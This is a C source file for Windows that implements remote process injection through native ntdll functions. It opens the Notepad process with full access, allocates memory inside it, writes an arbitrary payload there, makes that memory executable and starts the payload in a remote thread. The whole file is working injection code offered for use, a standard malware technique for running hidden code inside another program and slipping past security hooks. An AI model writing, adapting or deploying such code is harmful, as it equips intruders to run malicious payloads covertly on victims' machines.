#include "NativeApiInjection.h"

HANDLE
FetchRemoteProcessHandle
(
	_In_ LPCWSTR TargetProcess
)
{

	HANDLE			SnapHandle		= NULL;
	HANDLE			ProcessHandle	= NULL;
	PROCESSENTRY32W pe32			= { 0 };

	pe32.dwSize						= sizeof(pe32);

	if ((SnapHandle = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)) == NULL)
	{
		PRINT_ERROR("CreateToolhelp32Snapshot");
		return NULL;
	}

	if (!Process32FirstW(SnapHandle, &pe32))
	{
		PRINT_ERROR("Process32FirstW");
		CloseHandle(SnapHandle);
		return NULL;
	}

	do
	{
		if (_wcsicmp(pe32.szExeFile, TargetProcess) == 0)
		{

			if ((ProcessHandle = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pe32.th32ProcessID)) == NULL)
			{
				PRINT_ERROR("OpenProcess");
				CloseHandle(SnapHandle);
				return NULL;
			}

			CloseHandle(SnapHandle);

			return (ProcessHandle != NULL) ? ProcessHandle : NULL;

			break;
		}

	} while (Process32NextW(SnapHandle, &pe32));


	if (SnapHandle != NULL && SnapHandle != INVALID_HANDLE_VALUE)
		CloseHandle(SnapHandle);

	return NULL;

}

BOOLEAN
NativeApiInjection
(
	_In_ PVOID Payload,
	_In_ SIZE_T PayloadSize
)
{

	NTSTATUS			Status				= STATUS_SUCCESS;
	BOOL				State				= TRUE;

	HANDLE				ProcessHandle		= NULL;
	HANDLE				ThreadHandle		= NULL;
	PVOID				PayloadBuffer		= NULL;
	HMODULE				Ntdll				= NULL;

	OBJECT_ATTRIBUTES	OA					= { 0 };
	NativeApis			NtApis				= { 0 };

	DWORD				OldProtection		= 0;
	SIZE_T				BytesWritten		= 0;
	SIZE_T				RegionSize			= PayloadSize;

	RtlSecureZeroMemory(&OA, sizeof(OBJECT_ATTRIBUTES));
	OA.Length = sizeof(OBJECT_ATTRIBUTES);

	if ((ProcessHandle = FetchRemoteProcessHandle(L"Notepad.exe")) == NULL)
	{
		PRINT_ERROR("FetchRemoteProcessHandle");
		return FALSE;
	}

	if (!(Ntdll = GetModuleHandleW(L"Ntdll.dll")) || Ntdll == NULL)
	{
		PRINT_ERROR("GetModuleHandleW");
		return FALSE;
	}

	NtApis.NtAllocateVirtualMemory	= (NtAllocateVirtualMemory)GetProcAddress(Ntdll, "NtAllocateVirtualMemory");
	NtApis.NtWriteVirtualMemory		= (NtWriteVirtualMemory)GetProcAddress(Ntdll, "NtWriteVirtualMemory");
	NtApis.NtProtectVirtualMemory	= (NtProtectVirtualMemory)GetProcAddress(Ntdll, "NtProtectVirtualMemory");
	NtApis.NtCreateThreadEx			= (NtCreateThreadEx)GetProcAddress(Ntdll, "NtCreateThreadEx");
	NtApis.NtWaitForSingleObject	= (NtWaitForSingleObject)GetProcAddress(Ntdll, "NtWaitForSingleObject");
	NtApis.NtFreeVirtualMemory		= (NtFreeVirtualMemory)GetProcAddress(Ntdll, "NtFreeVirtualMemory");

	if (!NT_SUCCESS(Status = NtApis.NtAllocateVirtualMemory(ProcessHandle, &PayloadBuffer, 0, &PayloadSize, (MEM_COMMIT | MEM_RESERVE), PAGE_READWRITE)))
	{
		NTERROR("NtAllocateVirtualMemory", Status);
		State = FALSE; goto _END_FUNC;
	}

	INFO("[0x%p] Payload Buffer Address", PayloadBuffer);

	if (!NT_SUCCESS(Status = NtApis.NtWriteVirtualMemory(ProcessHandle, PayloadBuffer, Payload, RegionSize, &BytesWritten)))
	{
		NTERROR("NtWriteVirtualMemory", Status);
		State = FALSE; goto _END_FUNC;
	}

	INFO("[0x%p] Payload Address", Payload);

	if (!NT_SUCCESS(Status = NtApis.NtProtectVirtualMemory(ProcessHandle, &PayloadBuffer, &PayloadSize, PAGE_EXECUTE_READ, &OldProtection)))
	{
		NTERROR("NtProtectVirtualMemory", Status);
		State = FALSE; goto _END_FUNC;
	}

	if (!NT_SUCCESS(Status = NtApis.NtCreateThreadEx(&ThreadHandle, THREAD_ALL_ACCESS, &OA, ProcessHandle, PayloadBuffer, NULL, 0, 0, 0, 0, NULL)))
	{
		NTERROR("NtCreateThreadEx", Status);
		State = FALSE; goto _END_FUNC;
	}

	INFO("Wait For Thread To Finish Executing...");

	if (!NT_SUCCESS(Status = NtApis.NtWaitForSingleObject(ThreadHandle, FALSE, NULL)))
	{
		NTERROR("NtWaitForSingleObject", Status);
		State = FALSE; goto _END_FUNC;
	}

	OKAY("DONE!");

_END_FUNC:

	if (PayloadBuffer != NULL)
		if (!NT_SUCCESS(Status = NtApis.NtFreeVirtualMemory(ProcessHandle, &PayloadBuffer, &PayloadSize, MEM_RELEASE)))
			WARN("Failed To Release Virtual Memory!");

	if (ProcessHandle != NULL && ProcessHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ProcessHandle);

	if (ThreadHandle != NULL && ThreadHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ThreadHandle);

	return State;

}